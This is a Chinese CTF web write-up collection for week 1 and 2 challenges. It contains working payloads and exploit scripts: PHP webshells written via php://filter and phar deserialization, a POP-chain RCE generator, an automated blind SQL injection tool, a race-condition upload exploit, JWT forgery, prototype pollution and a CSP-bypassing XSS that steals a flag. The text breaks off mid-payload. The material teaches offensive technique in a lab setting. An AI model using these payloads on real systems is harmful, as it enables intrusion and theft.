# WEB

[返回官方 Writeup 目录](README.md) · [返回仓库首页](../../README.md)


<a id="week-1"></a>

## WEEK1

<a id="challenge-12"></a>

### 保卫玉米

web签到题，考察的是发送请求，修改请求头，学习抓包。

1. 访问 `/?name=cornguard`，通过 GET 参数验证。

2. 向 `/join` 发送表单 POST：`action=join`。

3. 访问 `/terminal` 时将 `User-Agent` 改为精确值 `Corn Terminal`。

4. 进入游戏，点击“部署防线”，在敌人碰到玉米前正常击杀前两波

5. 第三波 Boss 有 9999 HP，剩余普通炮弹无法将其击杀。这里可以看到源码逻辑

```Plain Text
els.start.addEventListener('click', async () => {

const data = await request('/api/start', {method: 'POST'});

...

});

els.fire.addEventListener('click', async () => {

const data = await request('/api/fire', {

method: 'POST',

headers: {'Content-Type': 'application/json'},

body: JSON.stringify({damage: battle.default_damage})

});

if (data.flag) {

els.flagText.textContent = data.flag;

els.flagOutput.classList.remove('hidden');

}

});
```



/api/fire 的 damage 完全由前端传⼊

拦截发往 `/api/fire` 的请求：

```Plain Text
POST /api/fire HTTP/1.1  
Content-Type: application/json  
  
{"damage":35}
```

将请求体改成：

\{"damage":10000\}

服务端错误地信任客户端伤害值，Boss 被击杀并在 JSON 响应的 `flag` 字段中返回 Flag。

<a id="challenge-20"></a>

### ezphp

考察的是php函数特性和最基础的死亡exit绕过

```PHP
<?php
ob_start();
session_start();
highlight_file(__FILE__);

include("flag.php");

if (!isset($_GET['num'])) {
    exit;
}

$num = $_GET['num'];

if (!is_string($num)) {
    die("xiexie 不喜欢数组。");
}

if ($num == 411413) {
    die("这都无法做到吗!");
}

if (preg_match("/[a-z\\.]/i", $num)) {
    die("xiexie感觉你应该没办法了!!");
}

if (!strpos($num, "0")) {
    die("玉米说以防万一再试试这个!!!");
}

if (intval($num, 0) === 411413) {
    $_SESSION['ezphp_level1'] = true;
    header("Location: death.php");
    exit;
}

echo "<p>好像还差一点。</p>";
?>
```

intval\($num, 0\)的含义

`intval` 的第二个参数为 `0` 时，PHP 会根据字符串前缀判断进制：

0x\.\.\.  → 十六进制  

0\.\.\.   → 八进制  

其他    → 十进制

把十进制 `411413` 转成八进制：411413\(decimal\) = 1443425\(octal\)

所以一个候选值是：01443425。但它还不能直接使用。

在第三个判断：

```Plain Text
if (!strpos($num, "0")) {  
    die(...);  
}`
```

对字符串：strpos\("01443425", "0"\) // 返回 0

而 PHP 中：\!0 === true。最后在前面加一个空格。使用：01443425

逐条检查：

|判断|结果|原因|
|---|---|---|
|`$num == 411413`|不成立|宽松比较时这个数值字符串按十进制看是 `1443425`，不是 `411413`。|
|字母/点过滤|不命中|内容只有空格和数字。|
|`strpos($num, "0")`|返回 `1`|`0` 不再位于下标 `0`。|
|`intval($num, 0)`|`411413`|`intval` 跳过空格后识别前导 `0`，按八进制解析。|

浏览器地址栏中的空格必须 URL 编码为 `%20`，因此最终 payload：/?num=%2001443425

成功后服务器会：

```Plain Text
$_SESSION['ezphp_level1'] = true;  
header("Location: death.php");
```

浏览器会带着 `PHPSESSID` 自动跳转到第二关。

```Plain Text
<?php
session_start();

if (empty($_SESSION['ezphp_level1'])) {
    http_response_code(404);
    exit("not found");
}

highlight_file(__FILE__);

if (!isset($_GET['filename'], $_POST['content'])) {
    exit;
}

$filename = $_GET['filename'];
$content = $_POST['content'];

if (!is_string($filename) || !is_string($content)) {
    exit("说了xiexie不喜欢数组。");
}

// hint：普通相对路径会写入站点根目录 /var/www/html/。
$written = @file_put_contents(
    $filename,
    "<?php exit;?>" . $content
);

if ($written === false) {
    exit("写入失败。");
}

echo "xiexie吞了吞口水，他好像知道自己失败了";
?>
```

核心代码在

```Plain Text
$filename = $_GET['filename'];
$content = $_POST['content'];

$written = @file_put_contents(
    $filename,
    "<?php exit;?>" . $content
);
```

可控点有两个：

1. `filename`：可控写入目标。

2. `content`：可控写入内容，但前面被强行拼接了 `<?php exit;?>`。

主要思路是利用 PHP Filter 消解前缀

`file_put_contents()` 支持 stream wrapper，因此可以将写入目标设置为：`php://filter/write=convert.base64-decode/resource=shell.php`

这意味着传入 `file_put_contents()` 的全部字节都会先经过 Base64 解码，再写进 `shell.php`。

使用下面的 PHP 代码：

`<?php system($_GET['c']);`

Base64：PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOw==

在前面加 `a`。程序会先拼接：\<?php exit;?\>

Base64 解码过滤器会忽略不属于 Base64 字符集的符号，但 `php` 和 `exit` 中的字母会参与解码。有效字母序列为：phpexit

长度是 `7`，不是完整 Base64 分组。补一个合法 Base64 字符 `a` 后：

`phpexita`

正好变成 `8` 个字符，即两个完整分组。后面的 payload 才会从正确的四字节边界开始解码。

因此最终 POST 的 `content` 是：aPD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOw==

Filter 解码后，文件前面会有 6 个不可打印垃圾字节，但后面会正确出现：

\<?php system\($\_GET\['c'\]\);

然后执行命令并读取 Flag

`/shell.php?c=cat%20/flag`

`%20` 是命令中空格的 URL 编码。页面先输出几个乱码字节，随后会显示：

SYC\{Y0u\_have\_alr3ady\_g0tten\_started\_w1th\_PHP\}

<a id="challenge-21"></a>

### 术之尽头

用dirsearch可以扫出`/robots.txt`，访问后页面提供一个假的路径，F12打开控制台可以发现真实路径`/truueechallenge.php`，访问即可查看源码

```PHP
<?php
error_reporting(0);

$cmd = trim(<<<'PHP'
<?php @eval($_POST['cmd']); ?>
PHP);

if (!isset($_GET['file'])) {
    highlight_file(__FILE__);
    exit("Please include your file.");
}

$file = str_replace(' ', '+', $_GET['file']);

if (base64_decode(substr($file, 25), true) !== $cmd) {
    die("blocked");
}

include $file;
```

关键点就是第二个 `if`：截去前 25 字符后base64\_decode，等于 `$cmd`（一句话木马）

`data://text/plain;base64,`刚好25字符，加上base64编码过的一句话木马，但是需注意为了避免`;`在到达PHP之前就被当成了参数分隔符，需要encode成`%3B`，再GET传入，即：

```Plain Text
?file=data://text/plain%3Bbase64,PD9waHAgQGV2YWwoJF9QT1NUWydjbWQnXSk7ID8+
```

蚁剑连接，`cat /tmp/flag`会提示权限不足，cat一下`start.sh`可以看到

```Bash
#!/bin/bash
set -e
if [ -z "${FLAG:-}" ]; then
    token="$(tr -dc 'a-f0-9' < /dev/urandom | head -c 32)"
    FLAG="$(printf '\123\131\103{%s}' "$token")"
fi
printf "%s\n" "$FLAG" > /tmp/flag
chown root:root /tmp/flag
chmod 700 /tmp/flag
unset FLAG
mkdir -p /var/www/html/primary /var/www/html/marstream
chown root:root /var/www/html/primary /var/www/html/marstream
chmod 777 /var/www/html/primary
chmod 755 /var/www/html/marstream
(
    cd /var/www/html/primary
    while :
    do
        cp -P * /var/www/html/marstream/ 2>/dev/null || true
        chmod 755 -R /var/www/html/marstream/ 2>/dev/null || true
        sleep 5s
    done
) &
exec apache2-foreground
```

`/tmp/flag`只有root能读，被锁死，并且无法从环境变量中读取，但是准备了两个目录

```Bash
chmod 777 /var/www/html/primary     # 能写
chmod 755 /var/www/html/marstream   # 能读、不能写，root 所有
```

再结合root循环

```Bash
(
    cd /var/www/html/primary
    while :
    do
        cp -P * /var/www/html/marstream/ 2>/dev/null || true
        chmod 755 -R /var/www/html/marstream/ 2>/dev/null || true
        sleep 5s
    done
) &
```

root 每 5 秒把`/primary`里的东西`cp -P`（不跟随软链接，只复制链接本身）到`/marstream`并`chmod 755 - R`，也就是说要想读 flag，只能借这个root复制过程：用可写的`/primary`控制`cp`的参数（文件名即选项），让 root 把 `/tmp/flag` 复制到我们可读的 `/marstream`

要做到这一点，只需要在 `/primary` 里放一个名为`-H`的文件：`cp -P *`展开后就变成`cp -P -H h1 /var/www/html/marstream/`

`-H`排在`-P`后面，覆盖它，只跟随命令行参数，而`h1`正好是命令行参数，于是 root 读出 `/tmp/flag`，写成普通文件 `marstream/h1`，再被`chmod 755`，然后读取即可看到flag

```Bash
touch /var/www/html/primary/-H
ln -s /tmp/flag /var/www/html/primary/h1
----等5s---
ls -l /var/www/html/marstream/h1
cat /var/www/html/marstream/h1
```

师傅们的wp基本都是用的`-L`，`-H`和`-L`，一个只跟随命令行参数里的软链接，一个跟随所有软链接，做该题是道理是一样的

<a id="challenge-22"></a>

### 丹特丽安の書架

这道题是比较简单的SQL盲注，我只ban掉了空格，用内联注释/\*\*/替代空格就OK了

参考exp:

```Python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import re
import sys
import time
import urllib.parse
import urllib.request

URL = sys.argv[1] if len(sys.argv) > 1 else \
    "http://10087-6f0fe0e2-eacc-4cee-b269-1fef3bef42ac.challenge.ctfplus.cn/"
FLAG_RE = re.compile(r"SYC**\{**[^}]+**\}**")

def ask(expr):
    """SQL 布尔表达式 -> True/False。"""
    sql = "1'/**/and/**/(%s)#" % expr.replace(" ", "/**/")
    url = URL + "?id=" + urllib.parse.quote(sql)
    for _ in range(3):
        try:
            html = urllib.request.urlopen(url, timeout=15).read().decode("utf-8", "replace")
            return 'class="verdict yes"' in html
        except Exception:
            time.sleep(0.5)
    raise SystemExit("[-] request failed: " + expr)

def length(expr):
    lo, hi = 0, 512
    while lo < hi:
        mid = (lo + hi) // 2
        if ask("length((%s))>%d" % (expr, mid)):
            lo = mid + 1
        else:
            hi = mid
    return lo

def dump(expr):
    """二分 ascii 拖出 ((expr)) 的字符串结果。"""
    out = []
    for i in range(1, length(expr) + 1):
        lo, hi = 0, 127
        while lo < hi:
            mid = (lo + hi) // 2
            if ask("ascii(substr((%s),%d,1))>%d" % (expr, i, mid)):
                lo = mid + 1
            else:
                hi = mid
        out.append(chr(lo))
    return "".join(out)

def lit(s):
    return "'" + s.replace("'", "''") + "'"

def rows(expr):
    return [x for x in dump(expr).split(",") if x]

def main():
    print("[*] target:", URL)
    if not ask("1=1") or ask("1=2"):
        raise SystemExit("[-] not injectable")
    print("[+] injection confirmed")

    db = dump("select database()")
    print("[+] database:", db)

    tables = rows(
        "select group_concat(table_name) from information_schema.tables "
        "where table_schema=%s" % lit(db))
    print("[+] tables:", ", ".join(tables))

    for table in tables:
        cols = rows(
            "select group_concat(column_name) from information_schema.columns "
            "where table_schema=%s and table_name=%s" % (lit(db), lit(table)))
        print("[+] columns: %s -> %s" % (table, ", ".join(cols)))

        # 不知道哪个列是 flag，逐列试 SYC{ 前缀
        for col in cols:
            like = "like 'SYC{%'"
            if not ask("exists(select 1 from `%s` where `%s` %s)"
                       % (table, col, like)):
                continue
            flag = dump("select `%s` from `%s` where `%s` %s"
                        % (col, table, col, like))
            m = FLAG_RE.search(flag)
            if m:
                print("\n[+] FLAG:", m.group(0))
                return

    raise SystemExit("[-] flag not found")

if __name__ == "__main__":
    main()

```

<a id="challenge-27"></a>

### ez\_pop

Exp

```Bash
<?php
// php-ser (RCE 版) payload 生成器 —— 简洁版
// 用法: php gen.php "cat /flag"
// 链子: A::__destruct -> B::__toString -> C::__invoke -> D::__call -> E::__get -> F::__set -> system()
  

// 类结构声明

class A { public $user; public $sign; }
class B { public $action; }
class C { public $target; public $method = "call_step"; }  // 不存在的方法 -> 触发 D::__call
class D { public $next; public $property = "read_step"; }  // 不存在的属性 -> 触发 E::__get
class E { public $sink; public $cmd; }                     // RCE 版：cmd 是攻击者可控的命令
class F { public $dummy; }  // 不用 private $flag_trigger：那会生成 "\0F\0..." 键名，URL 里带 %00


$cmd = isset($argv[1]) ? $argv[1] : 'whoami';
  
// 1. 倒序组装 POP 链
$f = new F();
$e = new E(); $e->sink = $f; $e->cmd = $cmd;   // sink 必须是 F，才会走到 F::__set
$d = new D(); $d->next = $e;
$c = new C(); $c->target = $d;
$b = new B(); $b->action = $c;
  
// 2. 序列化 B 并修改属性数量（1 -> 2），绕过 B::__wakeup (CVE-2016-7124，PHP < 7.0.10)
$b_ser = str_replace('O:1:"B":1:', 'O:1:"B":2:', serialize($b));
  
// 3. 构造逃逸载荷（闭合 user 的引号，注入恶意的 sign 属性，并提前用 } 闭合 A 对象）
$payload = '";s:4:"sign";' . $b_ser . '}';
  
// 4. 变长逃逸长度：admin(5) 换成 hacker(6)，每替换一次净增 1 字节而长度前缀不更新，
//    放 strlen($payload) 个 admin，解析指针正好落在我们埋的 '";' 上
$user = str_repeat("admin", strlen($payload)) . $payload;
  
echo "admin 个数 : " . strlen($payload) . "\n";
echo "user 长度  : " . strlen($user) . "\n\n";
echo "GET 请求参数如下：\n";
echo "?user=" . urlencode($user) . "&sign=1\n";
```

Payload

```Plain Text
?user=adminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadminadmin%22%3Bs%3A4%3A%22sign%22%3BO%3A1%3A%22B%22%3A2%3A%7Bs%3A6%3A%22action%22%3BO%3A1%3A%22C%22%3A2%3A%7Bs%3A6%3A%22target%22%3BO%3A1%3A%22D%22%3A2%3A%7Bs%3A4%3A%22next%22%3BO%3A1%3A%22E%22%3A2%3A%7Bs%3A4%3A%22sink%22%3BO%3A1%3A%22F%22%3A1%3A%7Bs%3A5%3A%22dummy%22%3BN%3B%7Ds%3A3%3A%22cmd%22%3Bs%3A9%3A%22cat+%2Fflag%22%3B%7Ds%3A8%3A%22property%22%3Bs%3A9%3A%22read_step%22%3B%7Ds%3A6%3A%22method%22%3Bs%3A9%3A%22call_step%22%3B%7D%7D%7D&sign=1
```

1. **变长逃逸**：`filter()` 不是 “过滤危险字符”，而是**改变字符串长度**。`serialize()` 已经把长度写死，替换后长度对不上，于是可以提前闭合字符串、自己注入序列化片段。

2. **POP 链 \+ 反 ****`__wakeup`**：`B::__wakeup()` 会把 `action` 置空，正路走不通，必须让 `__wakeup` 不执行。

链子：`A::__destruct → B::__toString → C::__invoke → D::__call → E::__get → F::__set → system()`

<a id="week-2"></a>

## WEEK2

<a id="challenge-35"></a>

### ez\_upload

文件内容过滤 \< php\_value auto\_prepend\_file和auto\_append\_file

预期解1

首先就是利用\.htaccess的文件包含功能，因为没有过滤php，所以是可以利用php伪协议。我们只要上传一个111\.txt，里面是base64编码后的一句话木马

```Plain Text
PD9waHAgQGV2YWwoJF9QT1NUWydjbWQnXSk7Pz4=
```

解码后是

```Plain Text
<?php @eval($_POST['cmd']);?>
```

再上传一个\.htaccess文件来进行包含

```Plain Text
AddType application/x-httpd-php .txt
php_val\
ue auto_pre\
pend_fi\
le "php://filter/convert.base64-decode/resource=111.txt"
```

可以使用\\加换行绕过。

然后就可以访问111\.txt来命令执行

![image\.png](assets/image%208.png)

预期解2

因为我在配置文件了开启了headers和rewrite模块，所以是可以利用重写引擎来做的。

直接上传一个\.htaccess

```Plain Text
RewriteEngine On
RewriteCond expr "file('/flag') =~ /(.+)/"
RewriteRule .* - [E=FLAG_CONTENT:%1]
Header set X-Test-Expr "%{FLAG_CONTENT}e"
```

再随意上传一个合法文件，去访问这个文件，在文件的响应头里就可以看到flag

![image\.png](assets/image%206.png)

这样一步到位，不用绕黑名单了。

这个payload意思就是

- 第一行`RewriteEngine On`开启URL重写引擎。

- `RewriteCond`定义一个重写条件，只有满足这个条件，紧接着的 `RewriteRule` 才会被执行。

- `expr`表达式进行判断和正则捕获/flag文件。

- `RewriteRule .* - [E=FLAG_CONTENT:%1]`设置一个环境变量来保存/flag文件内容

- `Header set X-Test-Expr "%{FLAG_CONTENT}e"`将环境变量写到响应头里。

<a id="challenge-47"></a>

### ez\_phar

访问/www\.zip

得到 class\.php / index\.php / upload\.php

class\.php ：

```PHP
class Cache {
    public $driver;
    public function __destruct() {
        if ($this->driver) { $this->driver->save(); }
    }
}
class FileDriver {
    public $path;
    public $data;
    public function save() { @file_put_contents($this->path, $this->data); }
}
```

Cache::\_\_destruct → FileDriver::save → file\_put\_contents，等于任意文件写。

index\.php 是触发点：

```PHP
if (isset($_GET['file'])) {
    $c = @file_get_contents($_GET['file']);
    if ($c !== false) echo "读取成功"; else echo "读取失败";
    exit;
}
```

file\_get\_contents 可以任意 wrapper，传 phar:// 就会解析归档 metadata 并 unserialize

upload\.php：

```PHP
$content = file_get_contents($_FILES['file']['tmp_name']);
if (substr($content, 0, 3) !== 'GIF') { echo "只允许 GIF 图片"; exit; }

$newName = bin2hex(random_bytes(16)) . '.gif';
move_uploaded_file($_FILES['file']['tmp_name'], 'uploads/' . $newName);

$info   = @getimagesize('uploads/' . $newName);
$isPhar = (strpos($content, '__HALT_COMPILER') !== false);
if (!$info || $info[0] > 8000 || $info[1] > 8000 || $isPhar) {
    usleep(500000);
    unlink('uploads/' . $newName);
    echo "不是合法图片，已删除";
} else { echo "上传成功"; }
```

① 前三字节 GIF  ② getimagesize 限制  ③ 宽高 ≤ 8000  ④ 内容不能含 \_\_HALT\_COMPILER

同时注意到

1. move\_uploaded\_file 在所有校验之前，文件先落盘，校验只决定"删不删"；

2. phar 格式强制 stub 里出现 \_\_HALT\_COMPILER\(\);， ④必然命中，文件必然被删。

所以只有 usleep\(500000\) 那 0\.5 秒可用

同时文件名是 bin2hex\(random\_bytes\(16\)\)，32 位hex，首页会渲染出来：

```PHP
<?php foreach (glob('uploads/*') as $img): ?>
  <img src="<?php echo $img; ?>" alt="">
<?php endforeach; ?>
```

/uploads/ 本身 403，但首页有 `<img src="uploads/xxxx.gif">`，抢窗口时把文件名读出来就行

然后构造 phar

对象：`Cache{driver: FileDriver{path:'/var/www/html/shell.php', data:'<?php system($_GET["cmd"]);?>'}}`

```PHP
<?php
class Cache { public $driver; }
class FileDriver { public $path; public $data; }

$fd = new FileDriver();
$fd->path = '/var/www/html/shell.php';
$fd->data = base64_decode('PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8+');
$c = new Cache(); $c->driver = $fd;

@unlink('/tmp/evil.phar');
$p = new Phar('/tmp/evil.phar');
$p->startBuffering();
$p->setStub("GIF89a\x01\x00\x01\x00<?php __HALT_COMPILER(); ?>");
$p->addFromString('t.txt', 't');
$p->setMetadata($c);
$p->stopBuffering();
unset($p);
rename('/tmp/evil.phar', '/tmp/evil.gif')
```

```Plain Text
O:5:"Cache":1:{s:6:"driver";O:10:"FileDriver":2:{s:4:"path";s:23:"/var/www/html/shell.php";s:4:"data";s:30:"<?php system($_GET["cmd"]); ?>";}}
```

接着抢窗口触发

一边 POST 上传（文件落盘后 0\.5 秒才删），一边狂拉 /index\.php 找 `uploads/[a-f0-9]{32}\.gif`，抢到立刻 GET phar://。

最后得到：

```Plain Text
GET /shell.php?cmd=cat%20/flag

HTTP/1.1 200 OK
SYC{c9fba77c-1599-4531-99d2-d9407a35e539}
```

EXP：

```Bash
import argparse, base64, io, re, sys, threading, time
import urllib.request, urllib.error, zipfile

DEFAULT_URL = "http://80-99c5d9f1-7e0d-4ac8-9c63-9e5fac024128.challenge.ctfplus.cn"
BOUNDARY = "----WebKitFormBoundary7MA4YWxkTrZu0gW"

PAYLOAD_B64 = (
    "R0lGODlhAQABADw/cGhwIF9fSEFMVF9DT01QSUxFUigpOyA/Pg0KwQAAAAEAAAARAAAAAQAAAAAAjgAAAE86"
    "NToiQ2FjaGUiOjE6e3M6NjoiZHJpdmVyIjtPOjEwOiJGaWxlRHJpdmVyIjoyOntzOjQ6InBhdGgiO3M6MjM6"
    "Ii92YXIvd3d3L2h0bWwvc2hlbGwucGhwIjtzOjQ6ImRhdGEiO3M6MzA6Ijw/cGhwIHN5c3RlbSgkX0dFVFsi"
    "Y21kIl0pOyA/PiI7fX0FAAAAdC50eHQBAAAAt9kPawEAAACoWmqFpAEAAAAAAAB0EvJkgyRiAwRh8uqOcXoy"
    "crIW3dECAAAAR0JNQg==")


def req(url, data=None, headers=None, timeout=5):
    r = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception:
        return None, b""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("url", nargs="?", default=DEFAULT_URL)
    ap.add_argument("--workers", type=int, default=6)
    ap.add_argument("--tries", type=int, default=8)
    args = ap.parse_args()
    base = args.url.rstrip("/")

    print("[1] GET /www.zip")
    st, body = req(base + "/www.zip", timeout=10)
    if st == 200 and body[:2] == b"PK":
        print("    %d 字节: %s" % (len(body), ", ".join(zipfile.ZipFile(io.BytesIO(body)).namelist())))
    else:
        print("    status=%s，拿不到备份，继续" % st)

    # 2. payload
    payload = base64.b64decode(PAYLOAD_B64)
    print("[2] payload %d 字节, head=%s, 含 __HALT_COMPILER=%s"
          % (len(payload), payload[:6].decode("latin1"), b"__HALT_COMPILER" in payload))

    # 3. 预检
    print("[3] /uploads/ -> %s   /shell.php -> %s"
          % (req(base + "/uploads/")[0], req(base + "/shell.php")[0]))
    if req(base + "/shell.php")[0] == 200:
        print("    [!] 实例上已有 shell，结果会失真；先 rm -f /dev/shm/shell.php")

    # 4. 竞争
    stop, hit, polls, t0 = threading.Event(), {}, [0], time.time()

    def poller():
        while not stop.is_set():
            st, html = req(base + "/index.php", timeout=3)
            polls[0] += 1
            if not html:
                continue
            for name in set(re.findall(r"uploads/([a-f0-9]{32}\.gif)", html.decode("utf-8", "replace"))):
                req("%s/index.php?file=phar://uploads/%s/t.txt" % (base, name), timeout=3)
                if req(base + "/shell.php", timeout=3)[0] == 200:
                    hit["name"] = name
                    hit["t"] = time.time() - t0
                    stop.set()
                    return

    def uploader():
        for i in range(1, args.tries + 1):
            if stop.is_set():
                return
            body = (("--%s\r\n" % BOUNDARY) +
                    'Content-Disposition: form-data; name="file"; filename="evil.gif"\r\n'
                    "Content-Type: image/gif\r\n\r\n").encode() + payload + \
                   ("\r\n--%s--\r\n" % BOUNDARY).encode()
            st, resp = req(base + "/upload.php", body,
                           {"Content-Type": "multipart/form-data; boundary=" + BOUNDARY})
            print("    upload #%d -> %s %s" % (i, st, resp.decode("utf-8", "replace").strip()))
            if stop.wait(0.05):
                return

    print("[4] 竞争: %d 线程轮询 + 串行上传" % args.workers)
    ts = [threading.Thread(target=poller, daemon=True) for _ in range(args.workers)]
    for t in ts:
        t.start()
    u = threading.Thread(target=uploader, daemon=True)
    u.start()
    u.join(timeout=90)
    stop.set()

    if "name" not in hit:
        print("[!] 没抢到（轮询 %d 次），再跑一次或调大 --workers" % polls[0])
        return 1
    print("[+] 命中 uploads/%s  （%.2fs，轮询 %d 次）" % (hit["name"], hit["t"], polls[0]))

    # 5. 读 flag
    print("[5] id   ->", req(base + "/shell.php?cmd=id")[1].decode("utf-8", "replace").strip())
    flag = req(base + "/shell.php?cmd=cat%20/flag")[1].decode("utf-8", "replace").strip()
    print("[6] flag ->", flag)
    return 0 if "SYC{" in flag else 1


if __name__ == "__main__":
    sys.exit(main())
```



<a id="challenge-50"></a>

### 大蒜哥

考察的是JWT弱密钥和原型链污染

一、信息收集

首页只有一个空壳，真正的逻辑在 /app\.js 里。读完之后能整理出完整接口：

```Plain Text
POST /api/register    {username, password}      用户名上限 10 位
POST /api/login       {username, password}      返回 {token}
GET  /api/vault       需要 Bearer token         返回 {mode, username, consoleScript}
GET  /api/admin/games 需要 owner 身份            返回游戏列表
```

普通用户登录后 mode 为 visitor，页面只渲染一个"购买虚拟币"的按钮，点了提示"余额不足，你根本没钱"。

/app\.js 的最后一行是一条容易被忽略的注释：

```Plain Text
// OWNER PROFILE // GARLIC #001
```



\#001 暗示 owner 的编号是 1。结合前端逻辑（mode 由服务端返回），可以推测服务端是用 token 里的某个 id 与 1 比较来判断 owner 的。

二、JWT 结构与弱密钥

注册一个普通用户并登录，拿到 token。它由三段组成，解出前两段：

```Plain Text
header  = {"alg":"HS256","typ":"JWT"}
payload = {"username":"u155b60","uid":2334,"iat":1795940166,"exp":1795947366,"iss":"garlic-private-server"}
```

有两个信息值得注意：

其一，算法是 HS256，也就是对称密钥，只要拿到密钥就能任意签发。 其二，claims 里带一个 uid，且新注册用户的 uid 是随机数（连续注册两个，会得到 2333、2334 这类值），并不是按用户名分配的。这说明 owner 判定用的是 uid，而不是用户名——这与前面 \#001 的暗示吻合。

HS256 的签名是：

```Plain Text
HMAC-SHA256(secret, base64url(header) + "." + base64url(payload))
```

所以只要拿到一个合法 token，就可以用字典逐个试 secret，重新算一遍签名并与 token 的第三段比较。

本题的密钥很短，普通字典即可命中：123123。

三、伪造 owner

拿到密钥后，把 payload 的 uid 改成 1，其余字段保留（iss 保持 garlic\-private\-server，iat/exp 用当前时间），重新签名即可。



用伪造的 token 请求 /api/vault：

```Plain Text
{"mode":"owner","username":"大蒜哥","consoleScript":"/api/admin/console-script"}
```



mode 变为 owner，并且服务端直接给出了管理员面板脚本的地址。用同一个 token 读取该脚本（GET /api/admin/console\-script），得到一段前端 JS，其中包含三样东西：

```Plain Text
const gta6Endpoint = "/api/admin/gta6/launch";
const gta6Entitlement = "gta6_play";
// 启动请求体
{ game: "gta6", settings: { quality: "ultra" } }
```



同时 /api/admin/games 返回五个游戏，其中"一男一女"（slug 为 one\-man\-one\-woman）是 locked 状态，而面板里点它触发的正是 GTA6 的启动请求——也就是说，"一男一女"就是 GTA6 的化名。

到这里目标明确：带着 owner token 调用 /api/admin/gta6/launch，让服务端认为当前账号拥有 gta6\_play 权益。



四、原型链污染

先发一个正常请求作为基线：

```Plain Text
POST /api/admin/gta6/launch
{"game":"gta6","settings":{"quality":"ultra"}}
```

返回 403：

```Plain Text
{"message":"GTA6 仍处于锁定状态"}
```

说明服务端在检查某个权益字段（gta6\_play），而当前账号没有。

关键在于 settings 会被服务端"合并"进某个内部对象。JavaScript 里 **proto** 是一个访问器（setter）：给对象赋 **proto** 会改写它的原型，而不是新增一个普通属性。而 JSON\.parse 会把 JSON 里的 "**proto**" 解析成一个普通自有属性（因为它只是字符串键），于是：

```Plain Text
服务端把 body.settings 合并到内部 settings 对象时（Object.assign 这类用 [[Set]] 的赋值），
遇到键 "__proto__"，触发了原型 setter，
内部对象的原型被改成 {"gta6_play": true}。
```

之后服务端读 settings\.gta6\_play，自身没有这个属性，就会顺着原型链找到 true，权益判定通过。

因此把请求体改成：

```Plain Text
{"game":"gta6","settings":{"quality":"ultra","__proto__":{"gta6_play":true}}}
```

返回 200：

```Plain Text
{"unlocked":true,"title":"一男一女 / GTA6","flag":"SYC{I_ReAlLy_WaNt_To_PlaY_GTA_6}"}
```

有两个"看起来也该成功但实际不行"的写法，顺便说明原因：



- 把 **proto** 放在请求体顶层（而不是 settings 里）无效——服务端只合并 settings，顶层的键不会被赋值到任何对象上；

- 写成 constructor\.prototype 无效——它只是一个叫 constructor 的普通键，赋值时不会触发原型改写，检查读的 settings\.gta6\_play 自然还是空。

<a id="challenge-51"></a>

### 三真借宝法

访问环境之后提示看源码

```Plain Text
<!-- 先辈批注：直书术式者，为庙祝所划；外引他山者，为法阵所阻。唯同源之响可入。 -->
```

“直书”是内联脚本，“外引”是外部脚本，“唯同源”说明只剩同源一条路。

看响应头，CSP 是：

```Plain Text
default-src 'none'; script-src 'self'; connect-src 'self'; img-src * data:; ...
```

`script-src 'self'` 正好对上“唯同源之响可入”：内联 `<script>`、`onerror`、外部脚本都不行，得找一个站内的、能返回 JS 的地址。顺手访问 `/flag` 是 403“只有三真先辈的月令可以翻阅万法宝箓”，目标就是让 Bot 带着 Cookie 去读。

结合CSP再扫一下路径，试到 `/jsonp?callback=test` 返回：

```Plain Text
test({"ok":true,"method":"三真借宝法"});
```

`Content-Type: application/javascript`，callback 完全没过滤——这就是“月镜无眼，唤其名则应”。

于是 `<script src="/jsonp?callback=<任意JS>">` 就成了同源 JS，CSP 绕过点找到

之后就是把`<script>`塞进页面，由于有黑名单，`<script>和</script>`行不通，多尝试一下可以发现两个：

- `<script/src=...>`：`script` 后面跟 `/`，不匹配

- `</script/>`：同样不匹配，而且浏览器能正常闭合

所以正文：

```Plain Text
<script/src=/jsonp?callback=<URL编码的JS>></script/>
```

payload 里只写 `fetch('/submit',...)`，发帖后 `/report` 该帖，首页出现 `EXEC` 帖就说明 JSONP 和同源 fetch 都通了

正式 payload 读`/flag`再投回`/submit`

```JavaScript
fetch('/flag')
  .then(r => r.text())
  .then(t => fetch('/submit', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: 'title=FLAG&content=' + encodeURIComponent(t)
  }));
```

把整段 JS 用 encodeURIComponent 编码后填进 callback

```Bash
<script/src=/jsonp?callback=fetch('%2Fflag').then(r%3D%3Er.text()).then(t%3D%3Efetch('%2Fsubmit'%2C%7Bmethod%3A'POST'%2Cheaders%3A%7B'Content-Type'%3A'application%2Fx-www-form-urlencoded'%7D%2Cbody%3A'title%3DFLAG%26content%3D'%2BencodeURIComponent(t)%7D))%3B></script/>
```

封贴，叩问，然后主页就能有FLAG帖

<a id="challenge-52"></a>

### 丹特丽安の書架\_revenge

这题是week1题目的加强版，ban掉了空格以及information\_schema，需要用无列名注入的方法去做

表名可以验证，和上一道题一样是`security`，但是列名是随机化的，用 MySQL 8 派生表位置别名按列序读取

核心payload：

```SQL
6'/**/and/**/(
  (select/**/c5/**/from/**/
    (select/**/*/**/from/**/security)/**/as/**/t(c1,c2,c3,c4,c5)
